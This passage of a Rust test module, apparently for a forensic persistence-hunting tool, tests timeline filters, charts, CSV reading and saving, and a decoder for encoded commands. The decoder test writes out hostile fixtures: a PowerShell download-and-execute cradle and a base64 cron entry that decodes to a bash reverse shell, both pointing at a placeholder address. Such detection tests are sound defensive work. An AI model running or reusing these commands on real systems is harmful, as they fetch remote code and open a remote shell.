        let of = |column: &str, text: &str, without: bool| Filter { holds: vec![Holds { column: column.into(), text: text.into(), without, ..Default::default() }], ..Default::default() }.apply(&t);
        // "temp" is in the command of one row and in the source of another: the column asked is the one read
        assert_eq!(Filter { text: "temp".into(), ..Default::default() }.apply(&t), vec![0, 1]);
        assert_eq!(of("command", "TEMP", false), vec![1]);
        assert_eq!(of("source", "temp", false), vec![0]);
        assert_eq!(of("command", "temp", true), vec![0, 2, 3, 4, 5]);
        assert_eq!(of("command", "program", false), vec![0, 2, 5], "Program Files and ProgramData");
        // the technique as the CSV has it and as the window writes it
        assert_eq!(of("technique", "windows_service", false), vec![1, 2]);
        assert_eq!(of("technique", "windows service", false), vec![1, 2]);
        assert_eq!(of("technique", "deleted", false), vec![2]);
        // the user it runs as, or the one who owns it
        assert_eq!(of("user", "www", false), vec![3]);
        assert_eq!(of("host", "dc", true), vec![0, 1, 3, 4]);
        // several add up
        let both = Filter { holds: vec![Holds { column: "command".into(), text: "c:\\".into(), without: false, ..Default::default() }, Holds { column: "command".into(), text: "program".into(), without: true, ..Default::default() }], ..Default::default() };
        assert_eq!(both.apply(&t), vec![1]);
        // a column of a later faramir is not asked about, and the row is not lost for it
        assert_eq!(of("colour", "red", false).len(), 6);
        assert_eq!(Holds { column: "command".into(), text: "temp".into(), without: true, ..Default::default() }.said(), "command without \"temp\"");
        // from the command line, and back from a view kept in a case
        let mut f = Filter::default();
        f.set("contains=Command:C:\\Windows").unwrap();
        f.set("not-contains=user:system").unwrap();
        assert_eq!(f.holds, vec![Holds { column: "command".into(), text: "C:\\Windows".into(), without: false, ..Default::default() }, Holds { column: "user".into(), text: "system".into(), without: true, ..Default::default() }]);
        assert_eq!(serde_json::from_str::<Filter>(&serde_json::to_string(&f).unwrap()).unwrap(), f);
        for bad in ["contains=temp", "contains=colour:red", "not-contains=command:"] {
            assert!(Filter::default().set(bad).is_err(), "{bad}");
        }
    }

    #[test]
    fn what_is_left_out_comes_back_at_a_second_click() {
        let mut out = vec!["A".to_string()];
        toggle(&mut out, "B".into());
        assert_eq!(out, ["A", "B"]);
        toggle(&mut out, "A".into());
        assert_eq!(out, ["B"]);
    }

    /// `--ui-filter` builds the same filter a click does, part by part, and
    /// says what it takes when it is given something else.
    #[test]
    fn a_filter_is_built_from_the_command_line_part_by_part() {
        let mut f = Filter::default();
        for part in ["host=DC01", "technique=windows service", "found=deleted", "user=SYSTEM", "system=Windows", "hunt=significant", "hunt=candidate", "score=40", "hour=Sat,03", "from=2026-10-26", "to=2026-10-27 12:00:00", "not-host=SRV01", "not-host=WS02", "not-technique=registry run key", "marked", "gone"] {
            f.set(part).unwrap_or_else(|e| panic!("{part}: {e}"));
        }
        let asked = Filter {
            host: Some("DC01".into()),
            technique: Some("windows service".into()),
            found: Some("deleted".into()),
            user: Some("SYSTEM".into()),
            system: Some("windows".into()),
            states: Filter::flagged().states,
            score: Some((40, 100)),
            hour: Some((5, 3)),
            from: parse_time("2026-10-26 00:00:00"),
            to: parse_time("2026-10-27 12:00:00"),
            without_hosts: vec!["SRV01".into(), "WS02".into()],
            without_techniques: vec!["registry run key".into()],
            marked: true,
            gone: true,
            ..Default::default()
        };
        assert_eq!(f, asked);
        let mut f = Filter::default();
        f.set("score=20-39").unwrap();
        f.set("to=2026-10-26").unwrap();
        f.set("hunt=not_evaluated").unwrap();
        f.set("hour=monday,10").unwrap();
        assert_eq!((f.score, f.to, f.states[2], f.hour), (Some((20, 39)), parse_time("2026-10-26 23:59:59"), true, Some((0, 10))));
        assert_eq!((f.score_said().unwrap(), f.hour_said().unwrap()), ("score 20 to 39".to_string(), "Mon 10:00 UTC".to_string()));
        assert_eq!(Filter { score: Some((40, 100)), ..Default::default() }.score_said().unwrap(), "score 40+");
        for bad in ["hosts=0", "hosts=many", "hosts=5-2", "hosts=", "colour=red", "host=", "host", "score=high", "score=60-40", "score=0-101", "hour=03", "hour=sa,03", "hour=sat,24", "system=amiga", "hunt=odd", "from=yesterday", "marked=yes", "not-host="] {
            let mut f = Filter::default();
            let said = f.set(bad).expect_err(bad);
            assert!(said.starts_with(&format!("--ui-filter {bad}: ")) && said.contains("It takes host=NAME"), "{said}");
            assert_eq!(f, Filter::default(), "{bad} changed the filter");
        }
    }

    #[test]
    fn the_filter_narrows_by_every_part() {
        let t = sample();
        let all = Filter::default();
        assert!(all.is_empty());
        assert_eq!(all.apply(&t).len(), 6);
        assert_eq!(Filter::flagged().apply(&t), vec![1, 2, 3]);
        let f = Filter { host: Some("SRV01".into()), ..Default::default() };
        assert_eq!(f.apply(&t), vec![0, 1]);
        let f = Filter { technique: Some("windows service".into()), ..Default::default() };
        assert_eq!(f.apply(&t), vec![1, 2], "the live one and the deleted one are the same technique");
        // every word, any case, any column
        let f = Filter { text: "TEMP srv01".into(), ..Default::default() };
        assert_eq!(f.apply(&t), vec![1]);
        let f = Filter { text: "  ".into(), ..Default::default() };
        assert_eq!(f.apply(&t).len(), 6);
        // a span of time leaves out what has no date
        let f = Filter { from: parse_time("2026-10-26 00:00:00"), to: parse_time("2026-10-26 23:59:59"), ..Default::default() };
        assert_eq!(f.apply(&t), vec![1, 2]);
        let f = Filter { from: parse_time("2026-10-27 00:00:00"), ..Default::default() };
        assert_eq!(f.apply(&t), vec![3]);
        assert!(!f.is_empty());
        // kept in the case and read back; a view of a later faramir with a part this one lacks still opens
        let kept = Filter { text: "temp".into(), host: Some("SRV01".into()), states: Filter::flagged().states, from: Some(5), ..Default::default() };
        let json = serde_json::to_string(&SavedView { name: "mine".into(), filter: kept.clone(), by_score: true, ..Default::default() }).unwrap();
        let back: SavedView = serde_json::from_str(&json).unwrap();
        assert_eq!((back.name.as_str(), &back.filter, back.by_score), ("mine", &kept, true));
        let sparse: SavedView = serde_json::from_str(r#"{"name": "x", "filter": {"host": "DC01", "later": 1}, "colour": "red"}"#).unwrap();
        assert_eq!(sparse.filter.apply(&t), vec![2, 5]);
        // the views every case has
        let built = builtin_views();
        assert_eq!(built[0].filter.apply(&t).len(), 6);
        assert_eq!(built[1].filter.apply(&t), vec![1, 2, 3]);
        assert_eq!(built[2].filter.apply(&t), vec![1, 3]);
        assert!(built[3].filter.apply(&t).is_empty(), "every row of the sample is live");
        let mut names: Vec<&str> = built.iter().map(|v| v.name.as_str()).collect();
        names.dedup();
        assert_eq!(names.len(), built.len());
    }

    #[test]
    fn the_figures_of_the_charts() {
        let t = sample();
        let shown = Filter::default().apply(&t);
        assert_eq!(by_state(&t, &shown), [1, 1, 1, 1, 2]);
        let h = histogram(&t, &shown, 4);
        assert_eq!((h.buckets.len(), h.undated), (4, 2));
        assert_eq!(h.buckets.iter().map(|b| b.iter().sum::<u32>()).sum::<u32>(), 4);
        assert_eq!(h.buckets[0], [0, 1, 0, 0, 0]);
        assert_eq!(h.buckets[3], [0, 0, 0, 1, 2]);
        assert_eq!(h.max(), 3);
        assert_eq!(h.range(0).0, h.start);
        assert_eq!(h.range(3).1 + 1, h.start + 4 * h.step);
        assert!(h.range(3).1 >= t.span.unwrap().1);
        // one instant, and nothing at all
        let one = histogram(&t, &[3], 10);
        assert_eq!((one.max(), one.step), (1, 1));
        assert_eq!(histogram(&t, &[], 10), Histogram::default());
        assert_eq!(histogram(&t, &[4], 10).undated, 1);

        let hosts = by_host(&t, &shown);
        assert_eq!(hosts.iter().map(|h| h.0.as_str()).collect::<Vec<_>>(), vec!["SRV01", "lnx01", "DC01"], "the hosts with a significant row first");
        let m = matrix(&t, &shown, 10, 10);
        assert_eq!((m.hosts.len(), m.techniques.len()), (3, 2));
        let (h, k) = (m.hosts.iter().position(|x| x == "lnx01").unwrap(), m.techniques.iter().position(|x| x == "cron · user spool").unwrap());
        assert_eq!(m.cells[h][k], (1, 60));
        assert_eq!(matrix(&t, &shown, 1, 1).cells.len(), 1);
        let s = scores(&t, &shown);
        assert_eq!((s[2], s[3], s[6], s.iter().sum::<u32>()), (1, 1, 1, 3));
        let w = week_hours(&t, &shown);
        // 2026-10-26 is a Monday, 2026-10-28 a Wednesday, 2026-10-01 a Thursday
        assert_eq!((w[0][10], w[2][3], w[3][8]), (2, 1, 1));
        assert_eq!(top(&t, &shown, 2), vec![3, 1], "significant by score, then candidates");
        assert_eq!(top(&t, &shown, 10).len(), 3);
    }

    /// A timeline that passed through other hands is read: a byte order mark, the
    /// line ends of Windows, a line cut short, a quote left open, bytes that are
    /// not UTF-8. What is not a timeline at all is refused, and said.
    #[test]
    fn a_timeline_that_passed_through_other_hands_is_read() {
        let dir = std::env::temp_dir().join(format!("faramir_ui_odd_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("t.csv");
        let line = |host: &str, cmd: &str| format!("2026-01-03 00:00:00.000,{host},windows:persistence:registry_run_key,0,live,alice,,,,,,,{cmd},HKLM,habitual,0,,,");
        let load = |bytes: Vec<u8>| {
            std::fs::write(&path, bytes).unwrap();
            Timeline::load(&path)
        };
        // as a spreadsheet saves it: a byte order mark, CRLF
        let t = load(format!("\u{feff}{}\r\n{}\r\n{}\r\n", csv_out::HEADER, line("A", "a.exe"), line("B", "b.exe")).into_bytes()).unwrap();
        assert_eq!((t.rows.len(), t.odd_rows), (2, 0));
        assert_eq!((t.rows[0].cols[col::TIME].as_str(), t.rows[1].cols[col::COMMAND].as_str()), ("2026-01-03 00:00:00.000", "b.exe"));
        assert!(Timeline::check_header(&path).is_ok());
        // the header of before, and only a header
        assert_eq!(load(format!("{}\n", csv_out::LEGACY_HEADER).into_bytes()).unwrap().rows.len(), 0);
        // a line cut short, one with a column too many, and an empty one between them
        let t = load(format!("{}\n{}\n2026-01-04 00:00:00.000,C,windows:persistence:windows_service\n\n{},extra\n", csv_out::HEADER, line("A", "a.exe"), line("D", "d.exe")).into_bytes()).unwrap();
        assert_eq!((t.rows.len(), t.odd_rows), (3, 2));
        assert_eq!((t.rows[1].cols[col::HOST].as_str(), t.rows[1].cols[col::COMMAND].as_str(), t.rows[2].cols[col::COMMAND].as_str()), ("C", "", "d.exe"));
        // a quote left open takes what follows into one field: read, and counted
        let t = load(format!("{}\n{}\n2026-01-04 00:00:00.000,C,\"open,and,never,closed\n{}\n", csv_out::HEADER, line("A", "a.exe"), line("D", "d.exe")).into_bytes()).unwrap();
        assert_eq!((t.rows.len(), t.odd_rows), (2, 1));
        // bytes that are not UTF-8 (Latin-1 from another program): the row is read
        let mut bytes = format!("{}\n", csv_out::HEADER).into_bytes();
        bytes.extend_from_slice(b"2026-01-03 00:00:00.000,A,windows:persistence:registry_run_key,0,live,jos\xe9,,,,,,,C:\\caf\xe9.exe,HKLM,habitual,0,,,\n");
        let t = load(bytes).unwrap();
        assert_eq!((t.rows.len(), t.odd_rows), (1, 0));
        assert_eq!(t.rows[0].cols[col::COMMAND], "C:\\caf\u{fffd}.exe");
        // written back, every line has its 19 columns again
        let t = load(format!("{}\n2026-01-04 00:00:00.000,C,windows:persistence:windows_service\n", csv_out::HEADER).into_bytes()).unwrap();
        t.save(&path).unwrap();
        let back = Timeline::load(&path).unwrap();
        assert_eq!((back.rows.len(), back.odd_rows, back.rows[0].cols[col::HOST].as_str()), (1, 0, "C"));
        // what is not a timeline: empty, another table, a file that is not there
        assert!(load(Vec::new()).unwrap_err().contains("the file is empty"));
        assert!(load(b"\n\n".to_vec()).unwrap_err().contains("the file is empty"));
        assert!(load(b"a,b,c\n1,2,3\n".to_vec()).unwrap_err().contains("not a faramir timeline"));
        assert!(Timeline::check_header(&path).unwrap_err().contains("not a faramir timeline"));
        assert!(Timeline::load(&dir.join("none.csv")).is_err() && Timeline::check_header(&dir.join("none.csv")).is_err());
        // several files: the lines that are not whole are counted over all of them
        let (a, b) = (dir.join("a.csv"), dir.join("b.csv"));
        std::fs::write(&a, format!("{}\n{}\nshort\n", csv_out::HEADER, line("A", "a.exe"))).unwrap();
        std::fs::write(&b, format!("{}\nshort,too\n", csv_out::HEADER)).unwrap();
        assert_eq!(Timeline::load_many(&[a, b]).unwrap().odd_rows, 2);
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The script a command carries encoded is read out of it; what is not one is left alone.
    #[test]
    fn the_script_a_command_carries_encoded_is_read_out_of_it() {
        let utf16 = |s: &str| s.encode_utf16().flat_map(|u| u.to_le_bytes()).collect::<Vec<u8>>();
        let b64 = |bytes: &[u8]| {
            const A: &[u8; 64] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
            let mut out = String::new();
            for chunk in bytes.chunks(3) {
                let n = (chunk[0] as u32) << 16 | (*chunk.get(1).unwrap_or(&0) as u32) << 8 | *chunk.get(2).unwrap_or(&0) as u32;
                for k in 0..4 {
                    out.push(if k <= chunk.len() { A[(n >> (18 - 6 * k) & 63) as usize] as char } else { '=' });
                }
            }
            out
        };
        let script = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.7/a.ps1')";
        let enc = b64(&utf16(script));
        // every form of the switch PowerShell takes, quoted or not, with or without its padding
        for cmd in [
            format!("powershell.exe -NoP -W Hidden -EncodedCommand {enc}"),
            format!("powershell -enc {enc}"),
            format!("cmd /c powershell -e \"{enc}\""),
            format!("pwsh -ec {}", enc.trim_end_matches('=')),
            format!("POWERSHELL /ENCODEDCOMMAND {enc} -NonInteractive"),
        ] {
            assert_eq!(decoded(&cmd).as_deref(), Some(script), "{cmd}");
        }
        // -ep and -ex are other switches; a file after -e that is not base64 text is not a script
        assert_eq!(decoded(&format!("powershell -ep Bypass -File {enc}")), None);
        assert_eq!(decoded(r"powershell -ex Bypass C:\Users\Public\updater_service_host.ps1"), None);
        assert_eq!(decoded("powershell -e C:\\Tools\\run_the_inventory.ps1"), None);
        // a shell that decodes what it is handed
        assert_eq!(decoded("User Cron: @reboot echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xOTguNTEuMTAwLjcvNDQ0NCAwPiYx | base64 -d | bash").as_deref(), Some("bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"));
        assert_eq!(decoded("sh -c 'echo aGVsbG8gd29ybGQgYWdhaW4= |base64 --decode|sh'").as_deref(), Some("hello world again"));
        // the text handed to FromBase64String, UTF-16 or not
        let inner = b64(&utf16("Start-Process calc.exe"));
        assert_eq!(decoded(&format!("powershell -c \"iex([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('{inner}')))\"")).as_deref(), Some("Start-Process calc.exe"));
        // two pieces, one under the other; the same piece twice is said once
        let two = format!("echo {} | base64 -d; echo {} | base64 -d; echo {} | base64 -d", b64(b"first piece of it"), b64(b"second piece of it"), b64(b"first piece of it"));
        assert_eq!(decoded(&two).as_deref(), Some("first piece of it\nsecond piece of it"));
        // nothing encoded, noise, and what is not text
        for cmd in ["", r"C:\Program Files\Common Files\svc.exe -k netsvcs", "/usr/sbin/cron -f", "base64 -d /etc/a_file_with_a_long_name_here", &format!("echo {} | base64 -d > /tmp/x", b64(&[0x7f, 0x45, 0x4c, 0x46, 2, 1, 1, 0, 0xff, 0xfe, 0x90, 0x80, 0x81, 0x82, 0x83, 0x84, 0x85]))] {
            assert_eq!(decoded(cmd), None, "{cmd}");
        }
        // base64 itself: lengths no encoder gives, a character outside the alphabet
        assert_eq!(base64("aGk="), Some(b"hi".to_vec()));
        assert_eq!(base64("aGk"), Some(b"hi".to_vec()));
        assert_eq!(base64("a"), None);
        assert_eq!(base64("aGk==="), None);
        assert_eq!(base64("aG k="), None);
        assert_eq!(base64("_-8="), Some(vec![0xff, 0xef]));
    }

    /// A timeline that cannot be written stays as it was, with no half-written file beside it.
    #[test]
    fn a_save_that_fails_leaves_nothing_beside_the_timeline() {
        let dir = std::env::temp_dir().join(format!("faramir_ui_save_fails_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let t = Timeline::from_rows(vec![Row::from_fields("2026-01-03 00:00:00.000", "A", "windows:persistence:registry_run_key", "a.exe", "habitual", "0")]);
        // where the timeline should go there is a folder with something in it: the rename fails
        let path = dir.join("t.csv");
        std::fs::create_dir_all(path.join("inside")).unwrap();
        assert!(t.save(&path).is_err());
        assert!(!dir.join("t.csv.tmp").exists(), "the half-written file was left");
        assert!(path.join("inside").is_dir());
        // and a folder that is not there
        assert!(t.save(&dir.join("none").join("t.csv")).is_err());
        // written where it can be: only the timeline is there
        let good = dir.join("good.csv");
        t.save(&good).unwrap();
        assert!(good.is_file() && !dir.join("good.csv.tmp").exists());
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The count of the rows marked follows each mark, whatever it does to the row.
    #[test]
    fn the_rows_marked_are_counted_as_they_are_marked() {
        let row = |h: &str| Row::from_fields("2026-01-03 00:00:00.000", h, "windows:persistence:registry_run_key", "a.exe", "habitual", "0");
        let mut t = Timeline::from_rows((0..2000).map(|i| row(&format!("H{i}"))).collect());
        let counted = |t: &Timeline| t.rows.iter().filter(|r| r.is_marked()).count();
        assert_eq!(t.marked, 0);
        for (at, verdict, notes) in [(3, "benign", ""), (3, "confirmed", "again"), (4, "", "a note alone"), (3, "", ""), (3, "", ""), (4, "suspicious", ""), (9999, "benign", "")] {
            t.mark(at, verdict, notes);
            assert_eq!(t.marked, counted(&t), "{at} {verdict} {notes}");
        }
        assert_eq!(t.marked, 1);
        // many at once, as --mark shown does
        for i in 0..2000 {
            t.mark(i, "benign", "");
        }
        assert_eq!((t.marked, counted(&t)), (2000, 2000));
        for i in 0..2000 {
            t.mark(i, "", "");
        }
        assert_eq!(t.marked, 0);
    }

    #[test]
    fn a_mark_changes_nothing_of_what_was_worked_out_of_the_row() {
        // the same entry on two hosts, and one that only one of them has
        let row = |host: &str, cmd: &str| Row::from_fields("2026-01-01 00:00:00", host, "windows:persistence:registry_run_key", cmd, "candidate", "30");
        let mut t = Timeline::from_rows(vec![row("A", "shared.exe"), row("B", "shared.exe"), row("B", "odd.exe")]);
        let before: Vec<(u16, u32, u16)> = t.rows.iter().map(|r| (r.on_hosts, r.host_id(), r.file)).collect();
        assert_eq!(before.iter().map(|b| b.0).collect::<Vec<_>>(), vec![2, 2, 1]);
        let only_one = Filter { hosts: Some((1, 1)), ..Default::default() };
        assert_eq!(only_one.apply(&t), vec![2]);
        // marked, the row is still what only one host has: the filter that shows it keeps showing it
        t.mark(2, "confirmed", "the odd one");
        t.mark(0, "benign", "");
        assert_eq!(t.rows.iter().map(|r| (r.on_hosts, r.host_id(), r.file)).collect::<Vec<_>>(), before);
        assert_eq!(only_one.apply(&t), vec![2], "a marked row left the filter by number of hosts");
        assert_eq!(t.marked, 2);
    }

    #[test]
    fn the_marks_are_written_as_faramir_writes_the_timeline() {
        let dir = std::env::temp_dir().join(format!("faramir_ui_data_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("t.csv");
        // a timeline as the exporter writes it
        let events: Vec<crate::event::Event> = (0..3)
            .map(|i| crate::event::Event {
                timestamp: format!("2026-10-2{i} 10:00:00.000"),
                computer: "SRV01".into(),
                artifact: "windows:persistence:registry_run_key".into(),
                event_id: 0,
                pid: 0,
                subject_username: String::new(),
                target_username: "bob".into(),
                processname: "a.exe".into(),
                commandline: Some(format!("C:\\a{i}.exe \"quoted, with a comma\"")),
                source_file: "SOFTWARE".into(),
                ..Default::default()
            })
            .collect();
        crate::csv_out::export_timeline(&events, &[], &Default::default(), &path, true).unwrap();
        let original = std::fs::read(&path).unwrap();

        let mut t = Timeline::load(&path).unwrap();
        assert_eq!(t.rows.len(), 3);
        t.save(&path).unwrap();
        assert_eq!(std::fs::read(&path).unwrap(), original, "read and written back, the file is the same");

        assert_eq!((t.marked, t.states.iter().sum::<usize>()), (0, 3));
        assert_eq!(format!("{}\n{}\n{}\n{}\n", csv_out::HEADER, t.line(0), t.line(1), t.line(2)).into_bytes(), original, "a row copied is the line of the file");
        t.mark(1, "suspicious", "seen in the alert, \"quoted\"");
        assert_eq!(t.marked, 1);
        t.save(&path).unwrap();
        let back = Timeline::load(&path).unwrap();
        assert_eq!((back.rows[1].cols[col::VERDICT].as_str(), back.rows[1].cols[col::NOTES].as_str()), ("suspicious", "seen in the alert, \"quoted\""));
        assert!(back.rows[1].is_marked() && !back.rows[0].is_marked());
        assert_eq!(Filter { marked: true, ..Default::default() }.apply(&back), vec![1]);
        assert_eq!(Filter { text: "ALERT".into(), ..Default::default() }.apply(&back), vec![1], "a search looks in the notes too");
        // faramir carries those marks onto the next timeline it writes
        let (marks, said) = crate::hunt::Marks::load(std::slice::from_ref(&path));
        assert!(said.iter().all(|e| e.severity() != crate::errors::Severity::Error), "{said:?}");
        assert_eq!(marks.len(), 1);

        std::fs::write(&path, "a,b,c\n1,2,3\n").unwrap();
        assert!(Timeline::load(&path).unwrap_err().contains("not a faramir timeline"));
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// The rows as one reader of the `csv` crate gives them, start to end:
    /// what the reading in pieces must give, whatever is in the file.
    fn rows_one_reader(path: &Path) -> (Vec<[String; COLUMNS]>, usize) {
        let mut reader = csv::ReaderBuilder::new().has_headers(true).flexible(true).from_path(path).unwrap();
        let (mut rows, mut odd) = (Vec::new(), 0);
        let mut rec = csv::ByteRecord::new();
        while reader.read_byte_record(&mut rec).unwrap() {
            if rec.len() != COLUMNS {
                odd += 1;
            }
            let mut cols: [String; COLUMNS] = Default::default();
            for (i, f) in rec.iter().take(COLUMNS).enumerate() {
                cols[i] = csv_out::undefuse(&String::from_utf8_lossy(f)).to_string();
            }
            rows.push(cols);
        }
        (rows, odd)
    }

    /// A timeline is read in pieces by several threads. Whatever a line holds
    /// (line breaks and commas inside quotes, two quotes for one, a quote in
    /// the middle of a field, a quote left open, a line cut short, CR LF, bytes
    /// that are not UTF-8) and wherever a block ends, the rows are the ones
    /// one reader gives from start to end, in the same order.
    #[test]
    fn a_timeline_read_in_pieces_is_the_same_as_read_in_one_go() {
        let dir = std::env::temp_dir().join(format!("faramir_pieces_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let head = csv_out::HEADER;
        let plain = |i: usize, cmd: &str, notes: &str| format!("2026-10-28 08:{:02}:00.000,WS01,windows:persistence:registry_run_key,,present,alice,,p.exe,,bob,,,{cmd},src,habitual,0,,,{notes}", i % 60);
        let mut lines: Vec<String> = Vec::new();
        for i in 0..40 {
            lines.push(plain(i, "plain.exe -a", ""));
            lines.push(plain(i, "\"quoted, with a comma\"", "\"a note\nof two lines\r\nand a third\""));
            lines.push(plain(i, "\"two \"\"quotes\"\" inside\"", "\"\""));
            lines.push(plain(i, "a \"quote\" in the middle, of a field", "x\"y"));
            lines.push(plain(i, "\"closed\" and more", "\"ends with a quote\"\"\""));
            lines.push("cut,short".to_string());
            lines.push(plain(i, "more", "than,nineteen,columns"));
            lines.push(String::new());
        }
        let mut texts: Vec<(String, Vec<u8>)> = vec![
            ("lf".into(), format!("{head}\n{}\n", lines.join("\n")).into_bytes()),
            ("crlf".into(), format!("{head}\r\n{}\r\n", lines.join("\r\n")).into_bytes()),
            ("no_last_break".into(), format!("{head}\n{}", lines.join("\n")).into_bytes()),
            ("quote_left_open".into(), format!("{head}\n{}\n{}\n", lines[..9].join("\n"), plain(1, "\"never closed, and what follows\nis inside it", "")).into_bytes()),
            ("bom".into(), format!("\u{feff}{head}\n{}\n", lines[..5].join("\n")).into_bytes()),
            ("header_alone".into(), format!("{head}\n").into_bytes()),
            ("header_no_break".into(), head.as_bytes().to_vec()),
        ];
        let mut odd_bytes = format!("{head}\n").into_bytes();
        odd_bytes.extend_from_slice(b"2026-10-28 08:00:00.000,WS01,windows:persistence:registry_run_key,,present,al\xffce,,p.exe,,bob,,,\"caf\xe9, bar\",src,habitual,0,,,\n");
        texts.push(("not_utf8".into(), odd_bytes));
        for (name, bytes) in &texts {
            let path = dir.join(format!("{name}.csv"));
            std::fs::write(&path, bytes).unwrap();
            let (want, want_odd) = rows_one_reader(&path);
            // blocks of every small size: each line is at the edge of a block for one of them
            for block in (1..40).chain([64, 100, 257, 1000, 0]) {
                let reading = Reading { block, ..Default::default() };
                let t = Timeline::load_many_with(std::slice::from_ref(&path), &reading).unwrap_or_else(|e| panic!("{name}, blocks of {block}: {e}"));
                let got: Vec<&[String; COLUMNS]> = t.rows.iter().map(|r| &r.cols).collect();
                assert_eq!(got.len(), want.len(), "{name}, blocks of {block}");
                assert!(got.iter().zip(&want).all(|(a, b)| *a == b), "{name}, blocks of {block}: the rows are not the same");
                assert_eq!(t.odd_rows, want_odd, "{name}, blocks of {block}");
                assert_eq!((reading.done.load(std::sync::atomic::Ordering::Relaxed), reading.total.load(std::sync::atomic::Ordering::Relaxed)), (bytes.len() as u64, bytes.len() as u64), "{name}, blocks of {block}: how far it says it is");
            }
        }
        // what is not a timeline is refused as before, at any size of block
        for (name, bytes, said) in [("empty", &b""[..], "the file is empty"), ("other", &b"a,b,c\n1,2,3\n"[..], "not a faramir timeline"), ("other_no_break", &b"a,b,c"[..], "not a faramir timeline")] {
            let path = dir.join(format!("{name}.csv"));
            std::fs::write(&path, bytes).unwrap();
            for block in [1, 3, 0] {
                let e = Timeline::load_many_with(std::slice::from_ref(&path), &Reading { block, ..Default::default() }).unwrap_err();
                assert!(e.contains(said), "{name}: {e}");
            }
        }
        // a reading that is stopped ends, and says it was stopped
        let path = dir.join("lf.csv");
        let stopped = Reading { block: 16, ..Default::default() };
        stopped.cancel.store(true, std::sync::atomic::Ordering::Relaxed);
        assert_eq!(Timeline::load_many_with(std::slice::from_ref(&path), &stopped).unwrap_err(), CANCELLED);
        // several files: each row knows its file, as before
        let two = Timeline::load_many_with(&[dir.join("lf.csv"), dir.join("crlf.csv")], &Reading { block: 50, ..Default::default() }).unwrap();
        let of_one = rows_one_reader(&dir.join("lf.csv")).0.len();
        assert_eq!((two.rows.iter().filter(|r| r.file == 0).count(), two.rows.iter().filter(|r| r.file == 1).count()), (of_one, of_one));
        let _ = std::fs::remove_dir_all(&dir);
    }
}
